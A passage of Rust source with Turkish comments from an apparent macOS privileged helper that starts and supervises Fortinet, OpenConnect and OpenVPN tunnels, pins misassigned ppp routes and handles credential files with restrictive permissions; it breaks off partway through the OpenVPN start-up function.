/// Sinyal işleyicilerini kurar. exec ile başlayan motorlarda işleyiciler
/// varsayılana döner; motorun kendi sinyal davranışı değişmez.
fn catch_signals() {
    let h = on_signal as extern "C" fn(libc::c_int) as libc::sighandler_t;
    for sig in [libc::SIGTERM, libc::SIGHUP, libc::SIGINT] {
        unsafe { libc::signal(sig, h) };
    }
}

/// Yardımcıya sonlandırma sinyali geldi mi.
fn signalled() -> bool {
    SIGNALLED.load(Ordering::SeqCst)
}

/// Tünel sürecini izler: pid dosyasını yazar, bitince temizler. Uygulama
/// kapanırsa (stdin kapanır) ya da yardımcıya SIGTERM/SIGHUP/SIGINT gelirse
/// tüneli indirir.
fn supervise(id: &str, mut child: Child, cleanup: Vec<PathBuf>, hook: Option<LineHook>) -> R<u8> {
    catch_signals();
    let relayed = relay(&mut child, hook);
    let pid = child.id() as i32;
    let _ = fs::write(pid_file(id), format!("{pid}\n"));
    say!("MULTIGATE-PID: {pid}");
    let _ = io::stdout().flush();

    let closed = watch_stdin();
    if !cleanup.is_empty() {
        // Parola ve yapılandırma dosyaları: motor okuduktan hemen sonra sil.
        let paths = cleanup.clone();
        thread::spawn(move || {
            thread::sleep(Duration::from_secs(3));
            for p in paths {
                let _ = fs::remove_file(p);
            }
        });
    }
    // Sinyal ana iş parçacığından ve süreç henüz toplanmamışken gönderilir:
    // try_wait None dönerken pid hâlâ bu çocuğa aittir, başka sürece geçemez.
    let mut term_sent = false;
    let code = loop {
        match child.try_wait() {
            Ok(Some(st)) => break st.code().unwrap_or(1),
            Ok(None) => {}
            Err(_) => break 1,
        }
        if !term_sent && (closed.load(Ordering::SeqCst) || signalled()) {
            say!("MULTIGATE-INFO: uygulama bağlantıyı bıraktı, tünel kapatılıyor");
            let _ = io::stdout().flush();
            unsafe { libc::kill(pid, libc::SIGTERM) };
            term_sent = true;
        }
        thread::sleep(Duration::from_millis(200));
    };
    for path in cleanup {
        let _ = fs::remove_file(path);
    }
    if read_pid(id) == Some(pid) {
        let _ = fs::remove_file(pid_file(id));
    }
    // Motorun son satırları (ör. kimlik doğrulama hatası) EXIT'ten önce iletilsin.
    let deadline = Instant::now() + Duration::from_secs(2);
    while relayed.load(Ordering::SeqCst) < 2 && Instant::now() < deadline {
        thread::sleep(Duration::from_millis(50));
    }
    say!("MULTIGATE-EXIT: {code}");
    Ok(code.clamp(0, 255) as u8)
}

// ---------- Fortinet rota sabitleme ----------
//
// openfortivpn bölünmüş rotaları `route add -net A -netmask M -interface pppN`
// ile ekler. macOS çekirdeği bu rotanın arayüzünü pppN'in IP adresinden
// bulur; iki FortiGate aynı tünel IP'sini (ör. varsayılan havuzun ilk adresi)
// verdiğinde ikinci tünelin rotaları birinci ppp arayüzüne bağlanır ve trafik
// yanlış ağ geçidine gider. Tünel açılınca bu tünelin eklediği rotalar
// `-ifp pppN` ile kendi arayüzüne taşınır.

/// Yönlendirme tablosunda ppp arayüzüne bağlı bir IPv4 rotası.
#[derive(Debug, Clone, PartialEq, Eq)]
struct PppRoute {
    addr: u32,
    prefix: u8,
    iface: String,
}

fn parse_dest(s: &str) -> Option<(u32, u8)> {
    if s == "default" {
        return Some((0, 0));
    }
    let (a, p) = match s.split_once('/') {
        Some((a, p)) => (a, Some(p.parse::<u8>().ok()?)),
        None => (s, None),
    };
    let octets: Vec<u8> = a
        .split('.')
        .map(|o| o.parse().ok())
        .collect::<Option<_>>()?;
    if octets.is_empty() || octets.len() > 4 {
        return None;
    }
    let addr = (0..4).fold(0u32, |acc, i| {
        (acc << 8) | *octets.get(i).unwrap_or(&0) as u32
    });
    let prefix = p.unwrap_or((octets.len() * 8) as u8);
    (prefix <= 32).then_some((addr, prefix))
}

/// `netstat -rn -f inet` çıktısından ppp arayüzlerine bağlı rotalar. Karşı uç
/// (H) ve arayüze kendiliğinden eklenen kapsamlı (I) rotalar atlanır.
fn ppp_routes(out: &str) -> Vec<PppRoute> {
    let mut v = Vec::new();
    let mut started = false;
    for line in out.lines() {
        let cols: Vec<&str> = line.split_whitespace().collect();
        if cols.first() == Some(&"Destination") {
            started = true;
            continue;
        }
        if !started || cols.len() < 4 {
            continue;
        }
        let (dest, flags, iface) = (cols[0], cols[2], cols[3]);
        // G: ağ geçidi üzerinden giden rotalar (ör. tam tünelin varsayılan
        // rotası) taşınmaz; yalnızca openfortivpn'in arayüz rotaları.
        if flags.contains('H') || flags.contains('I') || flags.contains('G') || !is_ppp(iface) {
            continue;
        }
        if let Some((addr, prefix)) = parse_dest(dest).filter(|(_, p)| *p > 0) {
            v.push(PppRoute {
                addr,
                prefix,
                iface: iface.to_string(),
            });
        }
    }
    v
}

fn is_ppp(s: &str) -> bool {
    s.strip_prefix("ppp")
        .is_some_and(|n| !n.is_empty() && n.len() <= 4 && n.bytes().all(|b| b.is_ascii_digit()))
}

/// `ifconfig` çıktısındaki ppp arayüzleri ve IPv4 adresleri. Adresi
/// olmayan arayüz de listelenir (boş adresle).
fn parse_ppp_addrs(out: &str) -> Vec<(String, String)> {
    let mut v: Vec<(String, String)> = Vec::new();
    let mut cur: Option<String> = None;
    for l in out.lines() {
        if !l.starts_with(['\t', ' ']) {
            cur = l
                .split(':')
                .next()
                .filter(|n| is_ppp(n))
                .map(str::to_string);
            if let Some(c) = &cur {
                v.push((c.clone(), String::new()));
            }
        } else if let (Some(c), Some(rest)) = (&cur, l.trim_start().strip_prefix("inet ")) {
            let addr = rest.split_whitespace().next().unwrap_or("").to_string();
            if let Some(e) = v.iter_mut().rev().find(|(n, a)| n == c && a.is_empty()) {
                e.1 = addr;
            }
        }
    }
    v
}

fn ppp_addrs() -> Vec<(String, String)> {
    let mut cmd = Command::new("/sbin/ifconfig");
    clean(&mut cmd);
    match cmd.stdin(Stdio::null()).stderr(Stdio::null()).output() {
        Ok(o) => parse_ppp_addrs(&String::from_utf8_lossy(&o.stdout)),
        Err(_) => Vec::new(),
    }
}

/// Bu tünelin IP'sini taşıyan öbür ppp arayüzleri: rotası yanlışlıkla
/// oraya düşebilecek olanlar. Yalnızca bunlardan rota taşınır.
fn same_ip_ifaces(addrs: &[(String, String)], iface: &str) -> Vec<String> {
    let Some(ip) = addrs
        .iter()
        .find(|(n, a)| n == iface && !a.is_empty())
        .map(|(_, a)| a)
    else {
        return Vec::new();
    };
    addrs
        .iter()
        .filter(|(n, a)| n != iface && a == ip)
        .map(|(n, _)| n.clone())
        .collect()
}

fn read_ppp_routes() -> Vec<PppRoute> {
    let mut cmd = Command::new("/usr/sbin/netstat");
    clean(&mut cmd).args(["-rn", "-f", "inet"]);
    match cmd.stdin(Stdio::null()).stderr(Stdio::null()).output() {
        Ok(o) => ppp_routes(&String::from_utf8_lossy(&o.stdout)),
        Err(_) => Vec::new(),
    }
}

/// Motor başladıktan sonra eklenen ve aynı IP'li başka bir ppp arayüzüne
/// düşmüş rotalar.
fn misplaced(
    before: &[PppRoute],
    after: &[PppRoute],
    iface: &str,
    suspects: &[String],
) -> Vec<PppRoute> {
    after
        .iter()
        .filter(|r| r.iface != iface && suspects.contains(&r.iface))
        .filter(|r| {
            !before
                .iter()
                .any(|b| b.addr == r.addr && b.prefix == r.prefix)
        })
        .cloned()
        .collect()
}

fn dotted(v: u32) -> String {
    std::net::Ipv4Addr::from(v).to_string()
}

fn sockaddr_in_bytes(v: u32) -> [u8; 16] {
    let mut b = [0u8; 16];
    b[0] = 16;
    b[1] = libc::AF_INET as u8;
    b[4..8].copy_from_slice(&v.to_be_bytes());
    b
}

/// Yalnızca arayüz numarası dolu bir sockaddr_dl.
fn sockaddr_dl_bytes(index: u16) -> Vec<u8> {
    let len = std::mem::size_of::<libc::sockaddr_dl>();
    let mut b = vec![0u8; len];
    b[0] = len as u8;
    b[1] = libc::AF_LINK as u8;
    b[2..4].copy_from_slice(&index.to_ne_bytes());
    b
}

/// Rotayı çekirdeğin yönlendirme soketiyle (RTM_CHANGE) verilen arayüze
/// taşır. `route` aracı `-ifp` adını arayüz numarasına çevirmediği için
/// çekirdek aynı IP'li arayüzler arasında yine ilkini seçerdi; burada arayüz
/// numarası (IFP) ve o arayüzdeki adres (IFA) açıkça verilir.
fn rt_change(dst: u32, prefix: u8, iface: &str, ifaddr: u32) -> io::Result<()> {
    let name =
        std::ffi::CString::new(iface).map_err(|_| io::Error::from(io::ErrorKind::InvalidInput))?;
    let index = unsafe { libc::if_nametoindex(name.as_ptr()) };
    if index == 0 || index > u16::MAX as u32 {
        return Err(io::Error::from(io::ErrorKind::NotFound));
    }
    let mask = if prefix == 0 {
        0
    } else {
        u32::MAX << (32 - prefix as u32)
    };
    let mut addrs: Vec<u8> = Vec::new();
    addrs.extend_from_slice(&sockaddr_in_bytes(dst & mask)); // RTA_DST
    addrs.extend_from_slice(&sockaddr_dl_bytes(index as u16)); // RTA_GATEWAY
    addrs.extend_from_slice(&sockaddr_in_bytes(mask)); // RTA_NETMASK
    addrs.extend_from_slice(&sockaddr_dl_bytes(index as u16)); // RTA_IFP
    addrs.extend_from_slice(&sockaddr_in_bytes(ifaddr)); // RTA_IFA
    let hdr_len = std::mem::size_of::<libc::rt_msghdr>();
    let mut hdr: libc::rt_msghdr = unsafe { std::mem::zeroed() };
    hdr.rtm_msglen = (hdr_len + addrs.len()) as u16;
    hdr.rtm_version = libc::RTM_VERSION as u8;
    hdr.rtm_type = libc::RTM_CHANGE as u8;
    hdr.rtm_flags = libc::RTF_UP | libc::RTF_STATIC;
    hdr.rtm_addrs =
        libc::RTA_DST | libc::RTA_GATEWAY | libc::RTA_NETMASK | libc::RTA_IFP | libc::RTA_IFA;
    hdr.rtm_seq = 1;
    let mut msg = vec![0u8; hdr_len];
    unsafe {
        std::ptr::copy_nonoverlapping(
            &hdr as *const libc::rt_msghdr as *const u8,
            msg.as_mut_ptr(),
            hdr_len,
        )
    };
    msg.extend_from_slice(&addrs);
    let fd = unsafe { libc::socket(libc::PF_ROUTE, libc::SOCK_RAW, 0) };
    if fd < 0 {
        return Err(io::Error::last_os_error());
    }
    let n = unsafe { libc::write(fd, msg.as_ptr() as *const libc::c_void, msg.len()) };
    let err = io::Error::last_os_error();
    unsafe { libc::close(fd) };
    if n != msg.len() as isize {
        return Err(err);
    }
    Ok(())
}

/// `route -n get` ile rotanın gerçekten bu arayüzde olduğunu doğrular.
fn route_iface_is(dst: u32, iface: &str) -> bool {
    let mut cmd = Command::new("/sbin/route");
    clean(&mut cmd).args(["-n", "get", &dotted(dst)]);
    cmd.stdin(Stdio::null())
        .stderr(Stdio::null())
        .output()
        .map(|o| {
            String::from_utf8_lossy(&o.stdout)
                .lines()
                .any(|l| l.trim() == format!("interface: {iface}"))
        })
        .unwrap_or(false)
}

/// Bir seferde taşınacak en çok rota; fazlası hiç taşınmaz.
const MAX_PIN: usize = 256;

fn pin_routes(routes: &[PppRoute], iface: &str, ifaddr: u32) -> usize {
    let mut moved = 0;
    for r in routes {
        let res = rt_change(r.addr, r.prefix, iface, ifaddr);
        if res.is_ok() && route_iface_is(r.addr, iface) {
            moved += 1;
        } else {
            let why = res
                .err()
                .map(|e| e.to_string())
                .unwrap_or_else(|| "doğrulanamadı".into());
            say!(
                "MULTIGATE-INFO: rota {}/{} {iface} arayüzüne taşınamadı ({why})",
                dotted(r.addr),
                r.prefix
            );
        }
    }
    moved
}

/// Bütün Fortinet bağlantılarının paylaştığı kısa süreli kilit: motorun
/// başlamasından tünelin açılmasına ya da motorun bitmesine kadar tutulur.
/// Başka bir bağlantı en çok 30 sn bekler, alamazsa rotalarını sabitlemeden açılır.
fn routes_lock() -> Option<fs::File> {
    // "_" profil kimliklerinde geçemez, dolayısıyla hiçbir profilin kilidiyle çakışmaz.
    flock_named("_routes.lock", Duration::from_secs(30))
}

/// RUN_DIR altındaki adlandırılmış bir kilidi en çok `wait` boyunca bekler.
/// Dosya kapanınca (dönen değer düşünce) kilit bırakılır.
pub(crate) fn flock_named(name: &str, wait: Duration) -> Option<fs::File> {
    use std::os::fd::AsRawFd;
    let f = OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(false)
        .mode(0o600)
        .open(Path::new(RUN_DIR).join(name))
        .ok()?;
    let deadline = Instant::now() + wait;
    loop {
        if unsafe { libc::flock(f.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) } == 0 {
            return Some(f);
        }
        if Instant::now() > deadline {
            return None;
        }
        thread::sleep(Duration::from_millis(200));
    }
}

/// openfortivpn'in kendi bilgi satırı mı? Düzey öneki soyulmuş metni döner.
/// Sunucudan gelen metinler (ör. sertifika alanları) başka öneklerle ya da
/// satırın ortasında görünür; tam eşleşme bunları dışarıda bırakır.
fn info_text(line: &str) -> Option<&str> {
    Some(line.strip_prefix("INFO:")?.trim())
}

/// Motor başlamadan önce olmayan ve adresi olan ppp arayüzleri.
fn new_ppp_ifaces(old: &[String], now: &[(String, String)]) -> Vec<String> {
    now.iter()
        .filter(|(n, a)| !a.is_empty() && !old.contains(n))
        .map(|(n, _)| n.clone())
        .collect()
}

/// openfortivpn çıktısını izleyip tünel açılınca rotaları sabitleyen kanca.
///
/// openfortivpn kendi ppp arayüzünü IP adresinden bulur; iki tünel aynı IP'yi
/// aldığında ikincisi de kendini birincinin arayüzünde sanır ("Interface ppp0
/// is UP.") ve rotalarını oraya ekler. Bu yüzden arayüz motorun söylediğinden
/// değil, motor başlamadan önce olmayan tek yeni ppp arayüzünden belirlenir ve
/// uygulamaya `MULTIGATE-IFACE:` ile bildirilir.
///
/// Motorun çıktısında sunucudan gelen metinler de bulunabilir. Bu yüzden:
/// yalnızca tam eşleşen INFO satırı sayılır; kanca bir kez ve en çok 90
/// saniye çalışır; yalnızca bu tünelle aynı IP'yi taşıyan arayüzlerdeki,
/// motor başladıktan sonra eklenmiş rotalar taşınır; paylaşılan kilit
/// alınamadıysa hiçbir rota taşınmaz.
fn route_pinner() -> LineHook {
    use std::sync::Mutex;
    struct St {
        lock: Option<fs::File>,
        before: Vec<PppRoute>,
        old_ifaces: Vec<String>,
        done: bool,
    }
    let lock = routes_lock();
    if lock.is_none() {
        say!("MULTIGATE-INFO: rota kilidi alınamadı, rotalar sabitlenmeyecek");
    }
    let st = Arc::new(Mutex::new(St {
        done: lock.is_none(),
        lock,
        before: read_ppp_routes(),
        old_ifaces: ppp_addrs().into_iter().map(|(n, _)| n).collect(),
    }));
    {
        // Motor 90 sn içinde açılmazsa kanca kapanır. Kilit ise tutulmaya
        // devam eder: motor hâlâ çalışıyor ve rotalarını sonradan ekleyebilir.
        // Kilit bırakılsaydı sonraki bağlantının anlık görüntüsü bu tünelin
        // arayüzünü "önceden var" sayar, rotalarını da kendine taşıyabilirdi.
        // Kilit, tünel açılınca ya da motor bitip kanca düşünce bırakılır.
        let st = Arc::downgrade(&st);
        thread::spawn(move || {
            thread::sleep(Duration::from_secs(90));
            if let Some(st) = st.upgrade() {
                if let Ok(mut st) = st.lock() {
                    st.done = true;
                }
            }
        });
    }
    Arc::new(move |line: &str| {
        let Ok(mut st) = st.lock() else { return };
        if info_text(line) != Some("Tunnel is up and running.") {
            return;
        }
        if st.done {
            st.lock = None;
            return;
        }
        {
            st.done = true;
            // openfortivpn, aynı IP'yi başka bir arayüzde görünce kendi
            // arayüzüne adres atanmadan "Tunnel is up" diyebilir. Yeni
            // arayüzün adres alması kısa bir süre beklenir.
            let deadline = Instant::now() + Duration::from_secs(10);
            let (now, fresh) = loop {
                let now = ppp_addrs();
                let fresh = new_ppp_ifaces(&st.old_ifaces, &now);
                // Adresi henüz olmayan yeni bir arayüz varken karar verilmez:
                // biri adres alıp öbürü almamışken yanlışı seçilebilirdi.
                let pending = now
                    .iter()
                    .any(|(n, a)| a.is_empty() && !st.old_ifaces.contains(n));
                if (!fresh.is_empty() && !pending) || Instant::now() > deadline {
                    break (now, fresh);
                }
                thread::sleep(Duration::from_millis(200));
            };
            if let [iface] = fresh.as_slice() {
                say!("MULTIGATE-IFACE: {iface}");
                let suspects = same_ip_ifaces(&now, iface);
                let ifaddr = now
                    .iter()
                    .find(|(n, _)| n == iface)
                    .and_then(|(_, a)| a.parse::<std::net::Ipv4Addr>().ok())
                    .map(u32::from);
                if let (false, Some(ifaddr)) = (suspects.is_empty(), ifaddr) {
                    let wrong = misplaced(&st.before, &read_ppp_routes(), iface, &suspects);
                    if wrong.len() > MAX_PIN {
                        say!(
                            "MULTIGATE-INFO: {} rota taşınacaktı, sınır {MAX_PIN}; rotalar sabitlenmedi",
                            wrong.len()
                        );
                    } else if !wrong.is_empty() {
                        let n = pin_routes(&wrong, iface, ifaddr);
                        say!(
                            "MULTIGATE-INFO: {n}/{} rota {iface} arayüzüne sabitlendi",
                            wrong.len()
                        );
                    }
                }
            } else {
                say!("MULTIGATE-INFO: tünelin ppp arayüzü belirlenemedi, rotalar sabitlenmedi");
            }
            st.lock = None;
        }
    })
}

// ---------- komutlar ----------

fn status() -> R<u8> {
    // Yalnız çağıranın (ve sahipsiz) tünelleri; temizlik herkesinkinde.
    let me = caller();
    let show = |line: String| {
        if line_visible(&line, me, read_owner) {
            say!("{line}");
        }
    };
    // charon'a bir kez sorulur; açık tüneller ve sahiplik temizliği aynı
    // görüntüyü kullanır.
    let conns = ipsec::Conns::query();
    for line in ipsec::status_lines(&conns) {
        show(line);
    }
    ipsec::reap_excl_tmp();
    let Ok(entries) = fs::read_dir(RUN_DIR) else {
        return Ok(0);
    };
    for e in entries.flatten() {
        let name = e.file_name().to_string_lossy().to_string();
        if let Some(id) = name.strip_suffix(".pid").filter(|id| valid_id(id)) {
            match read_pid(id) {
                Some(pid) if is_tunnel(pid) => show(format!("{id} pid {pid}")),
                _ => {
                    let _ = fs::remove_file(e.path());
                }
            }
        } else if let Some(id) = name
            .strip_suffix(".ofv")
            .or_else(|| name.strip_suffix(".ovpn"))
            .or_else(|| name.strip_suffix(".ovpa"))
            .or_else(|| name.strip_suffix(".peer"))
            .or_else(|| name.strip_suffix(".peer.tmp"))
        {
            // Yarıda kalmış bir bağlantıdan arta kalan parola dosyası (ya da
            // ağ geçidi kaydı, yarıda kalmış yazımı).
            // Kilidi tutulan (bağlanmakta olan) profilinkine dokunma.
            if valid_id(id) && !id_busy(id) && !read_pid(id).is_some_and(is_tunnel) {
                let _ = fs::remove_file(e.path());
            }
        } else if let Some(id) = name.strip_suffix(".owner") {
            // Bekçisi sinyalle ölmüş bir bağlantının sahiplik kaydı. Motoru
            // hâlâ yaşıyorsa kayıt kalır (sahibi kesebilsin, başkası değil).
            // charon yanıt vermezse (bilinmiyor) kayıt kalır.
            if valid_id(id) && tunnel_state_with(id, || conns.loaded(id)) == ipsec::Loaded::No {
                let _ = fs::remove_file(e.path());
            }
        } else if name.ends_with(".wgid") {
            let id = fs::read_to_string(e.path())
                .unwrap_or_default()
                .trim()
                .to_string();
            // İşaretin adı içindeki kimlikten türemiyorsa bu kayıt değil.
            if !valid_id(&id) || name != wg_marker_name(&id) {
                continue;
            }
            match wg_iface(&id) {
                Some(iface) => show(format!("{id} wg {iface}")),
                None => {
                    let _ = fs::remove_file(e.path());
                    let _ = fs::remove_file(wg_conf(&id));
                }
            }
        }
    }
    Ok(0)
}

fn parse_flags(args: &[String]) -> R<Vec<(String, String)>> {
    let mut out = Vec::new();
    let mut it = args.iter();
    while let Some(flag) = it.next() {
        let val = it
            .next()
            .ok_or_else(|| format!("{flag} için değer eksik"))?;
        out.push((flag.clone(), val.clone()));
    }
    Ok(out)
}

fn take_id(args: &[String]) -> R<String> {
    let id = args.first().ok_or("profil kimliği eksik")?.clone();
    if !valid_id(&id) {
        return Err("geçersiz profil kimliği".into());
    }
    Ok(id)
}

fn connect_fortinet(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    let (mut host, mut port, mut user, mut realm, mut otp) = (None, None, None, None, None);
    let mut certs: Vec<String> = Vec::new();
    for (flag, val) in parse_flags(&args[1..])? {
        match flag.as_str() {
            "--host" if valid_host(&val) => host = Some(val),
            "--port" => port = Some(val.parse::<u16>().map_err(|_| "geçersiz port")?),
            "--user" if valid_value(&val, 128) => user = Some(val),
            "--cert" if valid_cert(&val) => certs.push(val.to_ascii_lowercase()),
            "--realm" if valid_realm(&val) => realm = Some(val),
            "--otp" if valid_otp(&val) => otp = Some(val),
            _ => return Err(format!("geçersiz seçenek ya da değer: {flag}")),
        }
    }
    let host = host.ok_or("--host eksik")?;
    let port = port.filter(|p| *p > 0).ok_or("--port eksik")?;
    let user = user.ok_or("--user eksik")?;
    let password = read_line(&mut io::stdin().lock())?;
    input_done();
    if !valid_value(&password, 256) {
        return Err("parola boş ya da geçersiz karakter içeriyor".into());
    }

    let ofv = find_bin("openfortivpn")?;
    run_dir()?;
    let (_lock, _owner) = claim(&id)?;

    // Rotaları doğru pppN'e sabitleyecek kanca. Anlık görüntü motor
    // başlamadan alınır; kilit, aynı anda açılan iki Fortinet tünelinin
    // rotalarının birbirine karışmasını önler. Kilit beklenirken parola
    // dosyası henüz diskte olmasın diye bu adım dosyadan önce gelir.
    let pinner = route_pinner();

    // Parola komut satırında görünmesin diye root'a ait, 0600 bir dosyaya
    // yazılır ve openfortivpn okuduktan hemen sonra silinir.
    let conf = Path::new(RUN_DIR).join(format!("{id}.ofv"));
    let _ = fs::remove_file(&conf);
    let mut c = format!(
        "host = {host}\nport = {port}\nusername = {user}\npassword = {password}\n\
         set-routes = 1\nset-dns = 0\npppd-use-peerdns = 0\n"
    );
    for cert in &certs {
        c.push_str(&format!("trusted-cert = {cert}\n"));
    }
    if let Some(r) = &realm {
        c.push_str(&format!("realm = {r}\n"));
    }
    OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(&conf)
        .and_then(|mut f| f.write_all(c.as_bytes()))
        .map_err(|e| format!("yapılandırma yazılamadı: {e}"))?;

    let mut cmd = Command::new(ofv);
    clean(&mut cmd).arg("-c").arg(&conf);
    if let Some(o) = &otp {
        // Tek kullanımlık kod: komut satırında görünmesinin sakıncası yok.
        cmd.arg(format!("--otp={o}"));
    }
    // Sinyal, süreç başlatılıp bekçi kurulana kadar gelse de bayrak kalır;
    // bekçi onu görüp motoru indirir (yoksa motor pid dosyasız yetim kalırdı).
    catch_signals();
    match cmd
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
    {
        Ok(child) => supervise(&id, child, vec![conf], Some(pinner)),
        Err(e) => {
            let _ = fs::remove_file(&conf);
            Err(format!("openfortivpn başlatılamadı: {e}"))
        }
    }
}

fn connect_openconnect(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    let (mut server, mut protocol, mut user, mut group) = (None, None, None, None);
    let mut pins: Vec<String> = Vec::new();
    for (flag, val) in parse_flags(&args[1..])? {
        match flag.as_str() {
            "--server" if valid_server(&val) => server = Some(val),
            "--protocol" if OC_PROTOCOLS.contains(&val.as_str()) => protocol = Some(val),
            "--user" if valid_value(&val, 128) => user = Some(val),
            "--pin" if valid_pin(&val) => pins.push(val),
            "--authgroup" if valid_group(&val) => group = Some(val),
            _ => return Err(format!("geçersiz seçenek ya da değer: {flag}")),
        }
    }
    let server = server.ok_or("--server eksik")?;
    let protocol = protocol.ok_or("--protocol eksik")?;
    let user = user.ok_or("--user eksik")?;
    // stdin: parola satırı, sonra doğrulama kodu satırı (boş olabilir).
    // Kilit hemen bırakılır; stdin'in geri kalanını bekçi izler.
    let (password, otp) = {
        let mut stdin = io::stdin().lock();
        (
            read_line(&mut stdin)?,
            read_line(&mut stdin).unwrap_or_default(),
        )
    };
    input_done();
    if !valid_value(&password, 256) {
        return Err("parola boş ya da geçersiz karakter içeriyor".into());
    }
    if !otp.is_empty() && !valid_otp(&otp) {
        return Err("doğrulama kodu yalnızca rakam olmalı".into());
    }

    let oc = find_bin("openconnect")?;
    run_dir()?;
    let (_lock, _owner) = claim(&id)?;

    let mut cmd = Command::new(oc);
    clean(&mut cmd)
        .arg(format!("--protocol={protocol}"))
        .arg(format!("--user={user}"))
        .arg("--passwd-on-stdin");
    for p in &pins {
        cmd.arg(format!("--servercert={p}"));
    }
    if let Some(g) = &group {
        cmd.arg(format!("--authgroup={g}"));
    }
    // "--" sunucu adresinin seçenek gibi yorumlanmasını engeller.
    cmd.arg("--")
        .arg(&server)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    // Sinyal, süreç başlatılıp bekçi kurulana kadar gelse de bayrak kalır;
    // bekçi onu görüp motoru indirir (yoksa motor pid dosyasız yetim kalırdı).
    catch_signals();
    let mut child = cmd
        .spawn()
        .map_err(|e| format!("openconnect başlatılamadı: {e}"))?;
    if let Some(mut si) = child.stdin.take() {
        // Parola, sonra (varsa) ikinci aşama kodu. Ardından stdin kapanır;
        // beklenmeyen bir soru gelirse openconnect EOF görüp vazgeçer.
        let _ = writeln!(si, "{password}");
        if !otp.is_empty() {
            let _ = writeln!(si, "{otp}");
        }
    }
    supervise(&id, child, Vec::new(), None)
}

/// Root'a ait 0700 dizinde, yalnız root'un okuyabileceği (0600) yeni bir dosya.
fn write_private(path: &Path, text: &str) -> R<()> {
    let _ = fs::remove_file(path);
    OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(path)
        .and_then(|mut f| f.write_all(text.as_bytes()))
        .map_err(|e| format!("dosya yazılamadı: {e}"))
}

/// `ovpn-up` stdin çerçevesi: parola satırı (kullanıcı yoksa boş),
/// yapılandırmanın bayt sayısı, ardından tam o kadar yapılandırma. Okuma
/// çerçevenin sonunda durur; stdin açık kalır ve bekçi onu izler.
fn read_ovpn_input(r: &mut impl BufRead, has_user: bool) -> R<(String, String)> {
    // Windows tünel süreci de aynı biçimi okur: işlev ortak dosyada.
    ovpn::read_input(r, has_user)
}

/// openvpn 2.7 öncesi `--dns-updown`'u tanımaz. `openvpn --version` ilk
/// satırından (ana, alt) sürümü çıkarır: "OpenVPN 2.7.10 aarch64-apple-darwin…",
/// "OpenVPN 2.7_rc2 …".
fn ovpn_version(first_line: &str) -> Option<(u32, u32)> {
    let v = first_line
        .strip_prefix("OpenVPN ")?
        .split_whitespace()
        .next()?;
    let mut parts = v.split(|c: char| !c.is_ascii_digit());
    let major = parts.next()?.parse().ok()?;
    let minor = parts.next()?.parse().ok()?;
    Some((major, minor))
}

fn ovpn_version_ok(first_line: &str) -> R<()> {
    match ovpn_version(first_line) {
        Some(v) if v >= (2, 7) => Ok(()),
        _ => Err("OpenVPN 2.7 ya da sonrası gerekli (brew upgrade openvpn)".into()),
    }
}

fn check_ovpn_version(bin: &Path) -> R<()> {
    // Eski sürümler --version'da 1 ile çıkar: çıkış koduna bakılmaz.
    let out = clean(&mut Command::new(bin))
        .env("OPENSSL_CONF", "/dev/null")
        .arg("--version")
        .stdin(Stdio::null())
        .output()
        .map_err(|e| format!("openvpn çalıştırılamadı: {e}"))?;
    let text = String::from_utf8_lossy(&out.stdout);
    ovpn_version_ok(text.lines().next().unwrap_or(""))
}

/// openvpn'in komut satırı (ikili hariç).
///
/// Yapılandırmadan önce: sunucu `verb`/`mute` iterek günlüğü susturamaz ya
/// da şişiremez (`--pull-filter`'da ilk eşleşen kazanır; yapılandırmadaki
/// filtreler bunlardan sonra gelir).
///
/// Yapılandırmadan sonra gelen seçenekler onu geçersiz kılar:
/// --script-security 1: yalnız ifconfig/route (macOS'ta tüneli kurmak için gerekli);
/// --dns-updown disable: 2.7'nin DNS betiği çalışmaz. Betik bölünmüş DNS
///   kuramazsa birincil servisin çözümleyicisini ezer; aynı anda açık başka
///   tünelleri bozardı. Bu yüzden itilen DNS ayarları uygulanmaz.
/// --auth-retry none: yanlış parolada yeniden sormadan çıkar.
/// --auth-nocache bilerek yok: parola dosyası silindikten sonra yeniden
///   anahtarlama (reneg-sec) ve yumuşak yeniden başlatma, parolayı
///   openvpn'in belleğinden alır; nocache ile dosyayı yeniden okumaya
///   çalışıp tüneli düşürürdü.
fn ovpn_args(conf: &Path, auth: Option<&Path>) -> Vec<std::ffi::OsString> {
    let mut v: Vec<std::ffi::OsString> = [
        "--pull-filter",
        "ignore",
        "verb",
        "--pull-filter",
        "ignore",
        "mute",
        "--config",
    ]
    .iter()
    .map(Into::into)
    .collect();
    v.push(conf.into());
    v.extend(
        [
            "--client",
            "--dev",
            "tun",
            "--script-security",
            "1",
            "--dns-updown",
            "disable",
            "--auth-retry",
            "none",
            "--verb",
            "3",
            "--suppress-timestamps",
        ]
        .iter()
        .map(Into::into),
    );
    if let Some(a) = auth {
        v.push("--auth-user-pass".into());
        v.push(a.into());
    }
    v
}

fn ovpn_up(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    let mut user = None;
    for (flag, val) in parse_flags(&args[1..])? {
        match flag.as_str() {
            "--user" if user.is_none() && valid_value(&val, 128) => user = Some(val),
            _ => return Err(format!("geçersiz seçenek ya da değer: {flag}")),
        }
    }
    let (password, raw) = read_ovpn_input(&mut io::stdin().lock(), user.is_some())?;
    input_done();
    let conf = ovpn::sanitize(&raw)?;
    if user.is_none() && conf.needs_auth {
        return Err("bu yapılandırma kullanıcı adı ve parola istiyor".into());
    }

    let bin = find_in(&OVPN_DIRS, "openvpn")?;
    check_ovpn_version(&bin)?;
    run_dir()?;
    let (_lock, _owner) = claim(&id)?;

    // Yapılandırma (özel anahtar içerir) ve parola, root'a ait 0600 dosyalarda
    // durur; openvpn başlangıçta okuyup belleğine alır, bekçi 3 sn sonra siler.
    let conf_path = Path::new(RUN_DIR).join(format!("{id}.ovpn"));
    let auth_path = Path::new(RUN_DIR).join(format!("{id}.ovpa"));
    let _ = fs::remove_file(&auth_path);
    write_private(&conf_path, &conf.text)?;
    if let Some(u) = &user {
        if let Err(e) = write_private(&auth_path, &format!("{u}\n{password}\n")) {
            let _ = fs::remove_file(&conf_path);
            return Err(e);
        }
    }

